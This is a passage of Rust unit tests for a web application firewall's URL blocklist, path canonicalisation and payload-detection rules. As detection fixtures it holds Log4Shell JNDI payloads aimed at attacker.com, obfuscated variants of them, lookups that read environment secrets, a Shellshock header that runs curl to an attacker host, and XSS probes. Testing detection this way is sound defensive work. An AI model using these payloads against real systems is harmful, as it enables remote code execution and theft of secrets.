            // when / then
            rejection(&[pattern]);
        }
    }

    #[test]
    fn should_normalise_repeated_slashes_before_matching() {
        // given
        let trie = rules(DEFAULT_BLOCKED_URLS);
        // when / then
        let blocked = [
            "//admin.php",
            "//edit.php",
            "//wp-admin/js/index.php",
            "//wp-content/admin.php",
            "//wp-includes/Requests/",
            "//cgi-bin/index.php",
            "///wp-admin/js/",
            "/wp-admin//js/",
        ];
        assert_urls(&trie, &blocked, &[]);
    }

    #[test]
    fn should_find_log4shell_payloads() {
        // given
        let matcher = default_substrings();
        // when / then: reported payload, common variants, obfuscation envelopes
        let blocked = [
            "/${jndi:ldap://127.0.0.1#bypass1.${hostName}.${date:MM-dd-yyyy}.example.com/}",
            "${jndi:ldap://attacker.com/x}",
            "${jndi:rmi://attacker.com/x}",
            "${jndi:dns://attacker.com/x}",
            "${${lower:j}ndi:ldap://x/}",
            "${${::-j}ndi:ldap://x/}",
            "${${env:NaN:-j}ndi:ldap://x/}",
        ];
        assert_substrings(&matcher, &blocked, &[]);
    }

    #[test]
    fn should_find_other_log4j_lookups() {
        // given
        let matcher = default_substrings();
        // when / then
        let blocked = [
            "${env:AWS_SECRET_ACCESS_KEY}",
            "X-Forwarded-For: ${env:DB_PASSWORD}",
            "${sys:user.home}",
            "${sys:java.class.path}",
        ];
        assert_substrings(&matcher, &blocked, &[]);
    }

    #[test]
    fn should_find_shellshock_header_injection() {
        // given
        let matcher = default_substrings();
        // when / then
        let blocked = [
            "() { :;}; /bin/bash -c 'curl http://attacker/'",
            "() { ignored;}; echo Content-Type: text/html",
        ];
        assert_substrings(&matcher, &blocked, &[]);
    }

    #[test]
    fn should_match_substrings_case_insensitively() {
        // given
        let matcher = default_substrings();
        // when / then
        assert_substrings(&matcher, &["${JNDI:ldap://x/}", "${Jndi:LDAP://x/}"], &[]);
    }

    #[test]
    fn should_find_reflected_xss_probes() {
        // given
        let matcher = default_substrings();
        // when / then: the query-string vector from the logs, then common payloads raw and encoded
        let blocked = [
            "sort=%3Cdetails%2Fopen%2Fontoggle%3D%22alert%601%60%22%3E",
            "q=<script>alert(1)</script>",
            "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
            "q=<svg onload=alert(1)>",
            "img onerror=alert(1)",
        ];
        assert_substrings(&matcher, &blocked, &[]);
    }

    #[test]
    fn should_pass_benign_text() {
        // given
        let matcher = default_substrings();
        // when / then
        let passed = [
            "/api/v1/users?name=jndi",
            "Mozilla/5.0 (X11; Linux x86_64)",
            "Bearer eyJhbGciOiJIUzI1NiJ9.abc",
            "",
        ];
        assert_substrings(&matcher, &[], &passed);
    }

    #[test]
    fn should_never_match_with_no_substrings() {
        // given
        let matcher = Substrings::of(&[]).expect("no substrings");
        // when / then
        assert!(matcher.0.is_empty());
        assert_substrings(&matcher, &[], &["${jndi:ldap://x/}"]);
    }

    #[test]
    fn should_reject_an_empty_substring() {
        // given / when / then
        assert!(Substrings::of(&[""]).is_err());
    }

    #[test]
    fn should_treat_non_origin_targets_as_malformed() {
        // given: the raw targets Java's isMalformedTarget was tested with
        let malformed = [
            ("GET", "https://foo.nl"),
            ("GET", "https://foo.nl/path"),
            ("POST", "http://10.0.0.1/x"),
            ("GET", "*"),
            ("CONNECT", "foo.nl:443"),
            ("GET", ""),
        ];
        for (method, target) in malformed {
            // when / then
            assert!(is_malformed_target(method, target), "{method} {target}");
        }
    }

    #[test]
    fn should_accept_origin_form_paths() {
        // given
        let accepted = [
            ("GET", "/"),
            ("GET", "/wp-admin"),
            ("POST", "/api/v1/users"),
            ("GET", "//double-slash"),
        ];
        for (method, target) in accepted {
            // when / then
            assert!(!is_malformed_target(method, target), "{method} {target}");
        }
    }

    #[test]
    fn should_accept_options_asterisk() {
        // given
        let waf = Waf::enforcing();
        // when
        let pattern = refused(&waf, Method::OPTIONS, "*", &[]);
        // then
        assert!(!is_malformed_target("OPTIONS", "*"));
        assert_eq!(pattern, None);
    }

    #[test]
    fn should_refuse_malformed_targets_as_hyper_parses_them() {
        // given
        let waf = Waf::enforcing();
        let malformed = [
            (Method::GET, "*"),
            (Method::CONNECT, "foo.nl:443"),
            (Method::GET, "ftp://foo.nl/x"),
        ];
        for (method, target) in malformed {
            // when
            let pattern = refused(&waf, method, target, &[]);
            // then
            assert_eq!(pattern.as_deref(), Some(MALFORMED_TARGET), "{target}");
        }
    }

    #[test]
    fn should_read_an_absolute_http_target_by_its_path() {
        // given: HTTP/2 always has scheme and authority; Tomcat strips them from HTTP/1 absolute-form
        let waf = Waf::enforcing();
        // when
        let plain = refused_get(&waf, "https://idp.example/ui/apps?x=1");
        let bare = refused_get(&waf, "https://idp.example");
        let probe = refused_get(&waf, "https://idp.example/.git/config");
        // then
        assert_eq!(plain, None);
        assert_eq!(bare, None);
        assert_eq!(probe.as_deref(), Some("**/.git/**"));
    }

    #[test]
    fn should_block_every_path_under_a_root_subtree() {
        // given
        let trie = rules(&["/**"]);
        // when / then
        assert_urls(&trie, &["/anything", "/a/b/c", "/"], &[""]);
    }

    #[test]
    fn should_refuse_non_canonical_paths_when_enforcing() {
        // given
        let waf = Waf::enforcing();
        for path in NON_CANONICAL {
            // when
            let pattern = refused_get(&waf, path);
            // then
            assert_eq!(pattern.as_deref(), Some(NON_CANONICAL_PATH), "{path}");
        }
    }

    #[test]
    fn should_answer_a_refusal_with_400_and_the_code() {
        // given
        let pattern = refused_get(&Waf::enforcing(), "/login;x=1").expect("refused");
        // when
        let (status, headers, body) = Waf::refusal_response(&pattern);
        // then
        assert_eq!(status, StatusCode::BAD_REQUEST);
        assert_eq!(headers, [(CONTENT_TYPE, "text/plain;charset=US-ASCII")]);
        assert_eq!(body, "___:9b9c109e");
    }

    #[test]
    fn should_pass_canonical_paths_when_enforcing() {
        // given
        let waf = Waf::enforcing();
        for path in CANONICAL {
            // when
            let pattern = refused_get(&waf, path);
            // then
            assert_eq!(pattern, None, "{path}");
            assert_eq!(canonical_violation(path), None, "{path}");
        }
    }

    #[test]
    fn should_explain_a_non_canonical_path() {
        // given: Java's LOG mode wrote this reason to the error log; the reason is all that is kept
        let expected = [
            ("/%73etup/mek/reveal", "%73 encodes 's' - send it unencoded"),
            ("/login;x=1", "path parameters (;) are not accepted"),
            ("/ui\\apps", "a backslash is not accepted"),
            ("/ui//apps", "empty path segments (//) are not accepted"),
            ("/ui%2Fapps", "%2F encodes a path separator"),
            ("/ui%5capps", "%5c encodes a path separator"),
            ("/ui/apps/%zz", "%zz is not a valid percent-escape"),
            ("/ui/apps/%4", "%4 is not a valid percent-escape"),
            ("/ui/apps/x/..", "dot segments (. and ..) are not accepted"),
        ];
        for (path, reason) in expected {
            // when
            let violation = canonical_violation(path);
            // then
            assert_eq!(violation.as_deref(), Some(reason), "{path}");
        }
    }

    #[test]
    fn should_ignore_non_canonical_paths_when_off() {
        // given
        let waf = Waf {
            canonical: CanonicalPaths::Off,
            ..Waf::enforcing()
        };
        // when
        let pattern = refused_get(&waf, "/%73etup/mek/reveal");
        // then
        assert_eq!(pattern, None);
    }

    #[test]
    fn should_keep_answering_blocked_urls_first() {
        // given
        let waf = Waf::enforcing();
        // when
        let pattern = refused_get(&waf, "/.git/config;x=1");
        // then
        assert_eq!(pattern.as_deref(), Some("**/.git/**"));
    }

    #[test]
    fn should_name_the_refused_pattern_without_answering() {
        // given
        let waf = Waf::enforcing();
        // when
        let probe = refused_get(&waf, "/.git/config");
        let non_canonical = refused_get(&waf, "/a//b");
        let plain = refused_get(&waf, "/old-page");
        // then
        assert_eq!(probe.as_deref(), Some("**/.git/**"));
        assert_eq!(non_canonical.as_deref(), Some(NON_CANONICAL_PATH));
        assert_eq!(plain, None);
    }

    #[test]
    fn should_scan_query_authority_and_headers_in_java_order() {
        // given
        let waf = Waf::enforcing();
        let shellshock = [("user-agent", "() { :;}; /bin/bash")];
        let second_value = [("accept", "text/html"), ("accept", "${JNDI:ldap://x/a}")];
        let cases: [(&str, Headers, Option<&str>); 7] = [
            ("/ui?sort=%3Cdetails%2Fopen%2Fontoggle%3D1", &[], Some("ontoggle")),
            ("/ui?q=%3CScript%3E", &[], Some("%3cscript")),
            ("/${jndi:ldap:x}", &[], Some("${jndi:")),
            ("/ui", &shellshock, Some("() {")),
            ("/ui", &second_value, Some("${jndi:")),
            ("/ui", &[("x-onerror", "1")], Some("onerror")),
            (
                "/ui?next=/apps",
                &[("user-agent", "Mozilla/5.0 (X11; Linux x86_64)")],
                None,
            ),
        ];
        for (target, headers, expected) in cases {
            // when
            let pattern = refused(&waf, Method::GET, target, headers);
            // then
            assert_eq!(pattern.as_deref(), expected, "{target} {headers:?}");
        }
    }

    #[test]
    fn should_match_header_values_that_are_not_utf8() {
        // given
        let waf = Waf::enforcing();
        let mut headers = HeaderMap::new();
        headers.insert(
            "x-note",
            axum::http::HeaderValue::from_bytes(b"\xff<SVG onload=1>").expect("opaque bytes"),
        );
        // when
        let pattern = waf.refused_pattern(&Method::GET, &Uri::from_static("/ui"), &headers);
        // then
        assert_eq!(pattern.as_deref(), Some("<svg"));
    }
}
